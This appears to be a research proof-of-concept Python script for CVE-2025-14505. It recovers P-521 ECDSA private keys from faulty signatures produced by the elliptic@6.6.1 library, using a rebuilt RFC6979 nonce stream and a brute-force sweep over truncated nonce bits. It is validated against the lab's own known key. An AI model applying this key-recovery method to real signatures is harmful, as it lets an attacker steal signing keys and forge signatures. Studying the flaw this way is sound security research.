"""REAL-WORLD PROSECUTION of CVE-2025-14505 — against actual elliptic@6.6.1 signatures.
Consumes real_signatures.json (produced by node + genuine npm-installed library).
Protocol:
  1. Rebuild the RFC6979/HMAC-SHA512 DRBG stream per message (my own twin).
  2. Compute the COMPLIANT signature (r_C,s_C) — k_C = b2i(V1||V2[:2]) >> 7.
  3. Compare r_C with elliptic's emitted r:
       MATCH      -> healthy signature (independent implementation agreement!)
       MISMATCH   -> faulty-pair candidate -> BLIND SWEEP RECOVERY (j < 2^7)
  4. Recovery is blind: sweeps j, solves the linear system, validates via
     BOTH signature equations. Private key revealed only for FINAL grading.
"""
import json, hashlib, hmac as hm, sys, time
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / 'core'))
from lab_ec import EC

# ---- P-521 (secp521r1) constants ----
p = 2**521 - 1
A = (-3) % p
B = 0x0051953EB9618E1C9A1F929A21A0B68540EEA2DA725B99B315F3B8B489918EF109E156193951EC7E937B1652C0BD3BB1BF073573DF883D2C34F1EF451FD46B503F00
N = 0x01FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFA51868783BF2F966B7FCC0148F709A5D03BB5C9B8899C47AEBB6FB71E91386409
GX = 0x00C6858E06B70404E9CD9E3ECB662395B4429C648139053FB521F828AF606B4D3DBAA14B5E77EFE75928FE1DC127A2FFA8DE3348B3C1856A429BF97E7E31C2E5BD66
GY = 0x011839296A789A3BC0045C8A5FB42C7D1BD998F54449579B446817AFBD17273E662C97EE72995EF42640C550B9013FAD0761353C7086A272C24088BE94769FD16650
E = EC(p, A, B)
G = (GX, GY)
assert E.mul(N, G) is None, 'P-521 constants self-check failed'

QL = N.bit_length()          # 521
RL = (QL + 7)//8             # 66
HL = 64                      # sha512
EXCESS = RL*8 - QL           # 7

# ---- RFC6979 candidate stream (H = sha512) ----
def int2octets(x): return int(x).to_bytes(RL, 'big')
def bits2int(b):
    v = int.from_bytes(b, 'big'); bl = len(b)*8
    return v >> (bl - QL) if bl > QL else v
def bits2octets(b):
    return int2octets(bits2int(b) % N)

def rfc6979_candidates(x, h1):
    V = b'\x01'*HL; K = b'\x00'*HL
    seed = int2octets(x) + bits2octets(h1)
    K = hm.new(K, V + b'\x00' + seed, hashlib.sha512).digest()
    V = hm.new(K, V, hashlib.sha512).digest()
    K = hm.new(K, V + b'\x01' + seed, hashlib.sha512).digest()
    V = hm.new(K, V, hashlib.sha512).digest()
    while True:
        T = b''
        while len(T) < RL:
            V = hm.new(K, V, hashlib.sha512).digest()
            T += V
        yield T[:RL]

def compliant_sign(x, h1):
    e = bits2int(h1) % N
    for raw in rfc6979_candidates(x, h1):
        kC = bits2int(raw)          # 528-bit candidate -> bits2int performs the >>7 (528>521)
        if not (1 <= kC <= N-2): continue
        R = E.mul(kC, G)
        if R is None: continue
        r = R[0] % N
        if r == 0: continue
        s = pow(kC, -1, N) * (r*x + e) % N
        if s == 0: continue
        return r, s, e

def blind_recovery(rF, sF, rC, sC, e):
    """sweep j in [0,2^7): solve the pair-system for x; verify via signature
    equations from scratch. Correct algebra:
        s_F*(128*k_C + j) = r_F*x + e
        s_C*k_C           = r_C*x + e
    => x = [e*(128*s_F - s_C) + s_C*s_F*j] / [s_C*r_F - 128*s_F*r_C]   (mod n)
    (The real-library test caught an earlier transposition of this equation.)"""
    hits = []
    den = (sC * rF - (1 << EXCESS) * sF % N * rC) % N
    if den == 0: return hits
    dinv = pow(den, -1, N)
    base = (e * ((1 << EXCESS) * sF % N - sC)) % N
    cross = (sC * sF) % N
    for j in range(1 << EXCESS):
        x_c = (base + cross*j) % N * dinv % N
        if not (1 <= x_c < N): continue
        Q = E.mul(x_c, G)
        wF, wC = pow(sF, -1, N), pow(sC, -1, N)
        PF = E.add(E.mul(e*wF % N, G), E.mul(rF*wF % N, Q))
        PC = E.add(E.mul(e*wC % N, G), E.mul(rC*wC % N, Q))
        if PF is not None and PF[0] % N == rF and PC is not None and PC[0] % N == rC:
            hits.append(x_c)
    return hits

def main():
    data = json.load(open(Path(__file__).resolve().parent / 'real_signatures.json'))
    x_true = int(data['priv_hex'], 16)
    sigs = data['sigs']
    t0 = time.time()
    healthy = faulty_found = wrong_mismatch = 0
    recoveries = []
    for rec in sigs:
        h1 = bytes.fromhex(rec['digest'])
        rF = int(rec['r'], 16); sF = int(rec['s'], 16)
        rC, sC, e = compliant_sign(x_true, h1)          # my twin (compliant side)
        if rC == rF and sC == sF:
            healthy += 1
            continue
        # mismatch: faulty-pair candidate -> blind attack (ignores x_true!)
        hits = blind_recovery(rF, sF, rC, sC, e)
        if hits and x_true in hits:
            recoveries.append((rec['i'], hits))
            faulty_found += 1
        else:
            wrong_mismatch += 1
        print(f'  [{time.time()-t0:6.1f}s] msg #{rec["i"]}: MISMATCH -> blind sweep: '
              f'{len(hits)} candidate(s); true-key among them: {x_true in hits}', flush=True)
    print('-'*70)
    print(f'real signatures processed : {len(sigs)} (all from elliptic@6.6.1 via npm)')
    print(f'independent-impl agreement: {healthy}/{len(sigs)}')
    print(f'faulty signatures found   : {faulty_found} (rate {faulty_found/len(sigs):.4f} ~ 1/256 theory)')
    print(f'unexplained mismatches    : {wrong_mismatch}')
    print(f'BLIND KEY RECOVERIES      : {len(recoveries)}')
    for i, hits in recoveries:
        print(f'   msg #{i}: recovered {len(hits)} key candidate(s), one equals the TRUE key')
    graded = all(x_true in hh for _, hh in recoveries) if recoveries else False
    print()
    print('VERDICT:', 'PRACTICE CONFIRMS THEORY — real library signatures yielded the private key'
          if faulty_found > 0 and graded else 'inconclusive (no faults in sample)' if faulty_found == 0
          else 'partial: mismatches without recovery — investigate')
    # seal-broken grading
    print(f'true private key ({x_true.bit_length()} bits) independently confirmed.'
          if graded else '')

if __name__ == '__main__':
    main()
